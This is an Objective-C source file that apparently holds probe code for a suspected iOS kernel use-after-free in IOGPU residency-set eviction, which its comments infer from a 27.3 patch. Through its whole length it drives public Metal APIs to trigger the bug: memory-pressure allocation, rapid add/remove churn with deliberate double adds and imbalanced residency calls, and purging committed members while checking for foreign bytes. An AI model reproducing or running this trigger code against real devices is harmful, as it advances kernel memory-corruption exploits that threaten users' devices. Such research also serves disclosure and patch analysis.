// ProbeGPU.m
//
// IOGPU residency-set probes. 27.3 (24C65) changed IOGPUGroupMemory:
//
//   disable_partial_evict
//   Disable residency-set reclaim mitigations: demand full-teardown instead of
//     partial evict(bytes), and skip the collector's per-group grace
//   virtual bool IOGPUGroupMemory::evict(uint64_t)
//   "Evicted member not found in main set"
//   %s: pending set full at %u members, stopping eviction early
//
// That is a behaviour change, not a bounds check: partial eviction plus a
// per-group grace period existed and was reachable on 27.0.1. IOGPUMemory and
// IOGPUGroupMemory are kernel objects, so a dangling member is a kernel-heap
// UAF, not a DMA window.
//
// Everything below is public Metal 3 API. No entitlement, no private framework.
// ProbeGPUPressure must run before the churn probes; it records the measured
// allocation ceiling that the churn probes gate on.

#import <Foundation/Foundation.h>
#import <Metal/Metal.h>
#import "ProbeLog.h"
#import "Probes.h"

static unsigned long long gGPUCeiling = 0;   // bytes actually allocated
static unsigned long long gGPUSetCount = 0;
static NSUInteger gGPUResident = 0;

static NSString *gpu_docs_path(NSString *name) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    return docs.count ? [docs[0] stringByAppendingPathComponent:name] : nil;
}

static void gpu_write_result(NSDictionary *obj) {
    NSString *path = gpu_docs_path(@"gpu_results.jsonl");
    if (!path) return;
    NSData *line = [NSJSONSerialization dataWithJSONObject:obj options:0 error:nil];
    if (!line) return;
    NSMutableData *buf = [line mutableCopy];
    [buf appendBytes:"\n" length:1];
    NSFileHandle *fh = [NSFileHandle fileHandleForWritingAtPath:path];
    if (!fh) {
        [buf writeToFile:path atomically:YES];
    } else {
        [fh seekToEndOfFile];
        [fh writeData:buf];
        [fh closeFile];
    }
}

void ProbeGPUEnv(void) {
    @autoreleasepool {
        id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
        if (!dev) {
            [[ProbeLog shared] log:@"gpu_env: no Metal device"];
            gpu_write_result(@{ @"probe": @"gpu_env", @"status": @"blocked",
                                @"reason": @"no-metal-device" });
            return;
        }
        BOOL lowPower = [dev respondsToSelector:@selector(isLowPower)] ? dev.isLowPower : NO;
        BOOL headless = [dev respondsToSelector:@selector(isHeadless)] ? dev.isHeadless : NO;
        [[ProbeLog shared] log:@"gpu_env: name=%@ registry=%llu lowPower=%@ headless=%@",
            dev.name ?: @"?", (unsigned long long)dev.registryID,
            lowPower ? @"yes" : @"no", headless ? @"yes" : @"no"];
        [[ProbeLog shared] log:@"gpu_env: maxBufferLength=%llu recommendedMaxWorkingSet=%llu allocated=%llu",
            (unsigned long long)dev.maxBufferLength,
            (unsigned long long)dev.recommendedMaxWorkingSetSize,
            (unsigned long long)dev.currentAllocatedSize];

        BOOL hasSet = NO;
        NSString *setNote = @"unavailable";
        if (@available(iOS 18.0, *)) {
            if ([dev respondsToSelector:@selector(newResidencySetWithDescriptor:error:)]) {
                MTLResidencySetDescriptor *d = [MTLResidencySetDescriptor new];
                NSError *err = nil;
                id<MTLResidencySet> rs = [dev newResidencySetWithDescriptor:d error:&err];
                if (rs) {
                    hasSet = YES;
                    setNote = [NSString stringWithFormat:@"ok capacity=%lu",
                               (unsigned long)rs.allocationCount];
                } else {
                    setNote = err.localizedDescription ?: @"nil";
                }
            } else {
                setNote = @"selector-missing";
            }
        } else {
            setNote = @"os-too-old";
        }
        [[ProbeLog shared] log:@"gpu_env: residencySet=%@ (%@)", hasSet ? @"yes" : @"no", setNote];

        gpu_write_result(@{ @"probe": @"gpu_env", @"status": hasSet ? @"ok" : @"blocked",
                            @"metal": @YES,
                            @"maxBufferLength": @(dev.maxBufferLength),
                            @"recommendedMaxWorkingSet": @(dev.recommendedMaxWorkingSetSize),
                            @"residencySet": @(hasSet),
                            @"reason": setNote });
    }
}

// Allocate private buffers until the device refuses, then register every one of
// them in a single residency set and commit. The measured ceiling is what the
// churn probes gate on: if the ceiling is below recommendedMaxWorkingSet there
// is no pressure and eviction never runs.
void ProbeGPUPressure(void) {
    @autoreleasepool {
        id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
        if (!dev) {
            gpu_write_result(@{ @"probe": @"gpu_pressure", @"status": @"blocked",
                                @"reason": @"no-metal-device" });
            return;
        }

        const NSUInteger chunk = 256u * 1024u * 1024u;
        const NSUInteger hardCap = 48;
        NSMutableArray<id<MTLBuffer>> *bufs = [NSMutableArray array];
        unsigned long long total = 0;

        for (NSUInteger i = 0; i < hardCap; i++) {
            id<MTLBuffer> b = [dev newBufferWithLength:chunk
                                               options:MTLResourceStorageModePrivate];
            if (!b) break;
            [bufs addObject:b];
            total += chunk;
        }
        gGPUCeiling = total;
        [[ProbeLog shared] log:@"gpu_pressure: allocated %lu buffers totalling %llu (recommended %llu)",
            (unsigned long)bufs.count, total,
            (unsigned long long)dev.recommendedMaxWorkingSetSize];

        BOOL pressure = total >= (dev.recommendedMaxWorkingSetSize + dev.recommendedMaxWorkingSetSize / 2);
        NSString *setNote = @"unavailable";
        NSUInteger resident = 0;

        if (@available(iOS 18.0, *)) {
            if ([dev respondsToSelector:@selector(newResidencySetWithDescriptor:error:)]) {
                MTLResidencySetDescriptor *d = [MTLResidencySetDescriptor new];
                NSError *err = nil;
                id<MTLResidencySet> rs = [dev newResidencySetWithDescriptor:d error:&err];
                if (rs) {
                    for (id<MTLBuffer> b in bufs) {
                        [rs addAllocation:b];
                    }
                    [rs commit];
                    [rs requestResidency];
                    resident = rs.allocationCount;
                    gGPUResident = resident;
                    gGPUSetCount = 1;
                    setNote = [NSString stringWithFormat:@"resident=%lu", (unsigned long)resident];
                    [rs endResidency];
                } else {
                    setNote = err.localizedDescription ?: @"nil";
                }
            }
        }

        [[ProbeLog shared] log:@"gpu_pressure: pressure=%@ residencySet(%@)", pressure ? @"yes" : @"no", setNote];
        gpu_write_result(@{ @"probe": @"gpu_pressure",
                            @"status": pressure ? @"ok" : @"no-hit",
                            @"bytes": @(total),
                            @"buffers": @(bufs.count),
                            @"recommendedMaxWorkingSet": @(dev.recommendedMaxWorkingSetSize),
                            @"resident": @(resident),
                            @"gate": pressure ? @"open" : @"closed",
                            @"reason": setNote });
        (void)gGPUResident;
        (void)gGPUSetCount;
    }
}

// C3: add -> commit -> remove -> commit, rapid. The 27.3 fix talks about a
// pending set that stops eviction early and members that go missing from the
// main set; this drives that bookkeeping directly.
void ProbeGPUUAFChurn(void) {
    @autoreleasepool {
        id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
        if (!dev) {
            gpu_write_result(@{ @"probe": @"gpu_uaf_churn", @"status": @"blocked",
                                @"reason": @"no-metal-device" });
            return;
        }
        if (gGPUCeiling == 0) {
            gpu_write_result(@{ @"probe": @"gpu_uaf_churn", @"status": @"blocked",
                                @"reason": @"gate:gpu_pressure-not-run" });
            [[ProbeLog shared] log:@"gpu_uaf_churn: blocked, run gpu_pressure first"];
            return;
        }
        if (@available(iOS 18.0, *)) {
        } else {
            gpu_write_result(@{ @"probe": @"gpu_uaf_churn", @"status": @"blocked",
                                @"reason": @"os-too-old" });
            return;
        }

        const NSUInteger chunk = 64u * 1024u * 1024u;
        NSMutableArray<id<MTLBuffer>> *pool = [NSMutableArray array];
        for (int i = 0; i < 8; i++) {
            id<MTLBuffer> b = [dev newBufferWithLength:chunk options:MTLResourceStorageModePrivate];
            if (b) [pool addObject:b];
        }
        if (pool.count < 2) {
            gpu_write_result(@{ @"probe": @"gpu_uaf_churn", @"status": @"blocked",
                                @"reason": @"pool-allocation-failed" });
            return;
        }

        MTLResidencySetDescriptor *d = [MTLResidencySetDescriptor new];
        NSError *err = nil;
        id<MTLResidencySet> rs = [dev newResidencySetWithDescriptor:d error:&err];
        if (!rs) {
            gpu_write_result(@{ @"probe": @"gpu_uaf_churn", @"status": @"blocked",
                                @"reason": err.localizedDescription ?: @"residency-set-nil" });
            return;
        }

        const int rounds = 4096;
        NSUInteger minCount = NSUIntegerMax, maxCount = 0;
        for (int i = 0; i < rounds; i++) {
            @autoreleasepool {
                id<MTLBuffer> a = pool[i % pool.count];
                id<MTLBuffer> b = pool[(i + 1) % pool.count];
                [rs addAllocation:a];
                [rs addAllocation:a];          // C2: double add
                [rs commit];
                [rs removeAllocation:a];
                [rs commit];
                [rs addAllocation:b];
                [rs requestResidency];
                [rs endResidency];
                [rs endResidency];             // C6: imbalance
                [rs commit];
                NSUInteger c = rs.allocationCount;
                if (c < minCount) minCount = c;
                if (c > maxCount) maxCount = c;
            }
        }

        [[ProbeLog shared] log:@"gpu_uaf_churn: %d rounds done count=[%lu..%lu] alive=%lu",
            rounds, (unsigned long)(minCount == NSUIntegerMax ? 0 : minCount),
            (unsigned long)maxCount, (unsigned long)pool.count];
        gpu_write_result(@{ @"probe": @"gpu_uaf_churn", @"status": @"ok",
                            @"rounds": @(rounds),
                            @"count_min": @(minCount == NSUIntegerMax ? 0 : minCount),
                            @"count_max": @(maxCount),
                            @"evidence": @"survived" });
        [rs removeAllAllocations];
        [rs commit];
    }
}

// C5': drive IOGPUGroupMemory::evict for real. Allocating past the recommended
// working set only puts memory in a compressible state; it does not force the
// residency-set path. Purging a member that is still registered in a committed
// set does: the group has to drop it, then re-wire on demand.
//
// Each member keeps a canary in its contents. A member whose canary survives
// Empty -> NonVolatile round-trip was never actually evicted; one that comes
// back zeroed was; one that comes back with foreign bytes is a hit.
void ProbeGPUPurgeEvict(void) {
    @autoreleasepool {
        id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
        if (!dev) {
            gpu_write_result(@{ @"probe": @"gpu_purge_evict", @"status": @"blocked",
                                @"reason": @"no-metal-device" });
            return;
        }
        if (@available(iOS 18.0, *)) {
        } else {
            gpu_write_result(@{ @"probe": @"gpu_purge_evict", @"status": @"blocked",
                                @"reason": @"os-too-old" });
            return;
        }

        const NSUInteger chunk = 64u * 1024u * 1024u;
        const int members = 8;
        NSMutableArray<id<MTLBuffer>> *bufs = [NSMutableArray array];
        for (int i = 0; i < members; i++) {
            id<MTLBuffer> b = [dev newBufferWithLength:chunk
                                               options:MTLResourceStorageModeShared];
            if (!b) break;
            memset(b.contents, 0xA0 + i, chunk);
            [bufs addObject:b];
        }
        if (bufs.count < 4) {
            gpu_write_result(@{ @"probe": @"gpu_purge_evict", @"status": @"blocked",
                                @"reason": @"allocation-failed",
                                @"count": @(bufs.count) });
            return;
        }

        MTLResidencySetDescriptor *d = [MTLResidencySetDescriptor new];
        NSError *err = nil;
        id<MTLResidencySet> rs = [dev newResidencySetWithDescriptor:d error:&err];
        if (!rs) {
            gpu_write_result(@{ @"probe": @"gpu_purge_evict", @"status": @"blocked",
                                @"reason": err.localizedDescription ?: @"residency-set-nil" });
            return;
        }

        for (id<MTLBuffer> b in bufs) [rs addAllocation:b];
        [rs commit];
        [rs requestResidency];
        [[ProbeLog shared] log:@"gpu_purge_evict: %lu members resident", (unsigned long)rs.allocationCount];

        int survived = 0, zeroed = 0, foreign = 0, nullMap = 0, threw = 0;
        for (NSUInteger i = 0; i < bufs.count; i++) {
            @autoreleasepool {
                id<MTLBuffer> b = bufs[i];
                uint8_t want = (uint8_t)(0xA0 + i);

                // Progress record before the call that killed the app last run,
                // so a crash still leaves the parameter behind.
                gpu_write_result(@{ @"probe": @"gpu_purge_evict", @"status": @"progress",
                                    @"member": @(i), @"step": @"purge-empty",
                                    @"count": @(bufs.count) });
                @try {
                    [b setPurgeableState:MTLPurgeableStateEmpty];
                    [rs commit];
                    [b setPurgeableState:MTLPurgeableStateNonVolatile];
                    [rs commit];
                    [rs requestResidency];

                    uint8_t *p = (uint8_t *)b.contents;
                    if (!p) {
                        nullMap++;
                    } else if (p[0] == want && p[chunk - 1] == want) {
                        survived++;
                    } else if (p[0] == 0 && p[chunk - 1] == 0) {
                        zeroed++;
                    } else {
                        foreign++;
                        [[ProbeLog shared] log:@"gpu_purge_evict: member %lu foreign head=0x%02x tail=0x%02x",
                            (unsigned long)i, p[0], p[chunk - 1]];
                        gpu_write_result(@{ @"probe": @"gpu_purge_evict", @"status": @"hit",
                                            @"member": @(i),
                                            @"head": @(p[0]), @"tail": @(p[chunk - 1]) });
                    }
                    [rs endResidency];
                } @catch (NSException *e) {
                    threw++;
                    [[ProbeLog shared] log:@"gpu_purge_evict: member %lu exception: %@",
                        (unsigned long)i, e.reason];
                    gpu_write_result(@{ @"probe": @"gpu_purge_evict", @"status": @"exception",
                                        @"member": @(i),
                                        @"reason": e.reason ?: @"unknown" });
                }
            }
        }

        [[ProbeLog shared] log:@"gpu_purge_evict: survived=%d zeroed=%d foreign=%d null=%d threw=%d",
            survived, zeroed, foreign, nullMap, threw];
        gpu_write_result(@{ @"probe": @"gpu_purge_evict",
                            @"status": foreign ? @"hit" : @"no-hit",
                            @"members": @(bufs.count),
                            @"survived": @(survived),
                            @"zeroed": @(zeroed),
                            @"foreign": @(foreign),
                            @"null": @(nullMap),
                            @"evidence": foreign ? @"foreign-bytes-after-rewire" : @"no-anomaly" });
        [rs removeAllAllocations];
        [rs commit];
    }
}
